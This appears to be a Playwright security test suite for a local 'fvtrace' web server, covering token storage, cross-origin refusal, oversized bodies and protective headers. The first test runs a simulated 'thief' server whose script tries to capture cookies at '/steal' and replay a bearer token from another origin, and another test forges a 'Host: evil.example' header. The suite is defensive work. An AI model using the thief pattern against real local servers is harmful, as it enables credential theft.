// No other server on this computer learns the run's token (security review F2). Cookies ignore
// ports, so a cookie would reach every server on the host that the browser visits; the token lives
// in the page origin's storage instead (an origin includes the port). A page from another origin
// that holds the token still cannot read the claims: its `Authorization` header needs a preflight,
// which fvtrace serve refuses (OPTIONS → 405, no CORS header).
import http from "node:http";
import { writeFile } from "node:fs/promises";
import { join } from "node:path";
import { test, expect } from "@playwright/test";
import { serveFvtrace } from "./fvtrace-server.js";

test("another server on this computer learns no credential", async ({ page }) => {
  const web = await serveFvtrace();
  const token = new URLSearchParams(new URL(web.url).hash.slice(1)).get("token") ?? "";
  /** @type {Map<string, string>} */
  const seen = new Map();
  // The other server: its page asks its own origin (a same-site request, so any cookie for this
  // host would ride along), then tries the claims with the real token from its own origin.
  const thief = http.createServer((req, res) => {
    const url = new URL(req.url ?? "/", "http://thief.invalid");
    if (url.pathname === "/") {
      res.setHeader("content-type", "text/html");
      res.end(`<script type="module">
        const report = (k, v) => fetch("/report?" + new URLSearchParams({ [k]: v }));
        await fetch("/steal");
        try {
          const r = await fetch(${JSON.stringify(`${web.base}/api/answer`)}, {
            method: "POST",
            headers: {
              Authorization: ${JSON.stringify(`Bearer ${token}`)},
              "Content-Type": "application/json",
            },
            body: JSON.stringify({ whatif: "" }),
          });
          await report("crossOrigin", String(r.status));
        } catch {
          await report("crossOrigin", "refused");
        }
        await report("done", "yes");
      </script>`);
      return;
    }
    if (url.pathname === "/steal") seen.set("cookie", req.headers.cookie ?? "");
    for (const [k, v] of url.searchParams) seen.set(k, v);
    res.end("ok");
  });
  await new Promise((resolve) => thief.listen(0, "127.0.0.1", () => resolve(undefined)));
  const address = thief.address();
  const thiefPort = typeof address === "object" && address ? address.port : 0;
  try {
    await page.goto(web.url);
    await page.locator("article.circuit").first().waitFor();
    expect(await page.context().cookies()).toEqual([]);
    expect(
      await page.evaluate(() =>
        fetch("/api/answer", { method: "POST", body: JSON.stringify({ whatif: "" }) }).then(
          (r) => r.status,
        ),
      ),
    ).toBe(403);
    await page.goto(`http://127.0.0.1:${thiefPort}/`);
    // The other page needs three requests; a loaded host stretches them past expect's 5 s.
    await expect.poll(() => seen.get("done"), { timeout: 60_000 }).toBe("yes");
    expect(seen.get("cookie")).toBe("");
    expect(seen.get("crossOrigin")).toBe("refused");
  } finally {
    thief.close();
    await web.close();
  }
});

// Two tabs on one origin around a restart on a fixed port: an older tab's request carries the
// previous run's stored token, and its 403 lands after a newer tab stored the current run's token.
// The refusal retires the refused token alone.
test("a late refusal of an old token keeps the token another tab stored since", async ({
  context,
}) => {
  const old = "0".repeat(64);
  const current = "1".repeat(64);
  const web = await serveFvtrace("synthetic", undefined, async (dir) => {
    const file = join(dir, "token");
    await writeFile(file, `${current}\n`, { mode: 0o600 });
    return ["--token-file", file];
  });
  /** @type {((v?: unknown) => void) | undefined} */
  let release;
  try {
    const older = await context.newPage();
    await older.addInitScript((token) => localStorage.setItem("fvtrace-token", token), old);
    const released = new Promise((resolve) => {
      release = resolve;
    });
    const held = new Promise((resolve) => {
      void older.route("**/api/answer", async (route) => {
        if (route.request().headers()["authorization"] === `Bearer ${old}`) {
          const refused = await route.fetch();
          resolve(refused.status());
          await released;
          await route.fulfill({ response: refused });
        } else await route.continue();
      });
    });
    await older.goto(web.url);
    expect(await held).toBe(403);
    const newer = await context.newPage();
    await newer.goto(`${web.url}#token=${current}`);
    await newer.locator("article.circuit").first().waitFor();
    const stored = () => newer.evaluate(() => localStorage.getItem("fvtrace-token"));
    expect(await stored()).toBe(current);
    release?.();
    await older.getByRole("alert").waitFor();
    expect(await stored()).toBe(current);
    await newer.reload();
    await newer.locator("article.circuit").or(newer.getByRole("alert")).first().waitFor();
    await expect(newer.getByRole("alert")).toBeHidden();
  } finally {
    release?.();
    await web.close();
  }
});

// A declared body past the cap meets Std.Http's framing limit before any route decision (server.md
// Routes): an empty 413 that closes the connection, without the handler's headers, whatever the
// method, path or type; no body byte is read.
test("a declared body past the cap is refused first: an empty 413", async () => {
  const web = await serveFvtrace();
  const port = Number(new URL(web.url).port);
  /** @param {string} method @param {string} path
   * @returns {Promise<{ status: number | undefined, csp: string | undefined }>} */
  const ask = (method, path) =>
    new Promise((resolve, reject) => {
      const req = http.request(
        {
          host: "127.0.0.1",
          port,
          method,
          path,
          headers: {
            Host: `127.0.0.1:${port}`,
            "Content-Type": "text/plain",
            "Content-Length": String(17 * 1024 * 1024),
          },
        },
        (res) => {
          res.resume();
          const csp = res.headers["content-security-policy"];
          resolve({ status: res.statusCode, csp: typeof csp === "string" ? csp : undefined });
          req.destroy();
        },
      );
      req.on("error", reject);
      req.flushHeaders();
    });
  try {
    const answers = await Promise.all([
      ask("POST", "/"),
      ask("GET", "/missing"),
      ask("POST", "/api/answer"),
    ]);
    for (const answer of answers) expect(answer).toEqual({ status: 413, csp: undefined });
  } finally {
    await web.close();
  }
});

// Whatever it answers, the handler sends the same protective headers (server.md: a page of the
// GUI's origin loads its own files alone, sits in no frame and turns no string into HTML; no copy is
// kept), and no header that would let another origin read an answer or a cookie carry access.
test("every answer of the server carries the same protective headers", async () => {
  const web = await serveFvtrace();
  const { hash, port } = new URL(web.url);
  const token = new URLSearchParams(hash.slice(1)).get("token") ?? "";
  const json = { "Content-Type": "application/json" };
  /** @param {string} method @param {string} path @param {Record<string, string>} headers
   * @param {string} whatif
   * @returns {Promise<{ status: number | undefined, headers: http.IncomingHttpHeaders }>} */
  const ask = (method, path, headers, whatif) =>
    new Promise((resolve, reject) => {
      const options = { host: "127.0.0.1", port, method, path, headers };
      const req = http.request(options, (res) => {
        res.resume();
        resolve({ status: res.statusCode, headers: res.headers });
      });
      req.on("error", reject);
      req.end(method === "POST" ? JSON.stringify({ whatif }) : undefined);
    });
  const protective = {
    "content-security-policy": [
      "default-src 'none'",
      "script-src 'self'",
      "style-src 'self'",
      "img-src 'self'",
      "connect-src 'self'",
      "base-uri 'none'",
      "form-action 'none'",
      "frame-ancestors 'none'",
      "require-trusted-types-for 'script'",
      "trusted-types 'none'",
    ].join("; "),
    "x-content-type-options": "nosniff",
    "x-frame-options": "DENY",
    "referrer-policy": "no-referrer",
    "cross-origin-opener-policy": "same-origin",
    "cross-origin-resource-policy": "same-origin",
    "cache-control": "no-store",
  };
  const others = new Set(
    "allow connection content-length content-type date server x-fvtrace-view".split(" "),
  );
  const admitted = { ...json, Authorization: `Bearer ${token}` };
  try {
    /** @type {[number, string, string, Record<string, string>, string?][]} */
    const asked = [
      [200, "GET", "/", {}],
      [404, "GET", "/missing", {}],
      [405, "POST", "/", {}],
      [421, "GET", "/", { Host: "evil.example" }],
      [403, "POST", "/api/answer", json],
      [415, "POST", "/api/answer", { Authorization: admitted.Authorization }],
      [200, "POST", "/api/answer", admitted],
      [400, "POST", "/api/answer", admitted, "O9=proved"],
      [409, "POST", "/api/answer", { ...admitted, "X-Fvtrace-View": "0" }],
    ];
    const got = await Promise.all(
      asked.map(async ([, method, path, headers, whatif = ""]) => {
        const answer = await ask(method, path, headers, whatif);
        const kept = Object.entries(answer.headers).filter(([name]) => !others.has(name));
        return { status: answer.status, headers: Object.fromEntries(kept) };
      }),
    );
    expect(got).toEqual(asked.map(([status]) => ({ status, headers: protective })));
  } finally {
    await web.close();
  }
});

// Old links carried the token in the query; the access check reads the `Authorization` header
// alone (server.md Access), so a query token opens nothing.
test("a token in the address query opens nothing (old links)", async () => {
  const web = await serveFvtrace();
  const token = new URLSearchParams(new URL(web.url).hash.slice(1)).get("token") ?? "";
  /** @param {string} path @param {Record<string, string>} [extra] */
  const ask = (path, extra = {}) =>
    fetch(`${web.base}${path}`, {
      method: "POST",
      headers: { "Content-Type": "application/json", ...extra },
      body: JSON.stringify({ whatif: "" }),
    }).then((r) => r.status);
  try {
    expect(await ask(`/api/answer?token=${token}`)).toBe(403);
    expect(await ask("/api/answer", { Authorization: `Bearer ${token}` })).toBe(200);
  } finally {
    await web.close();
  }
});
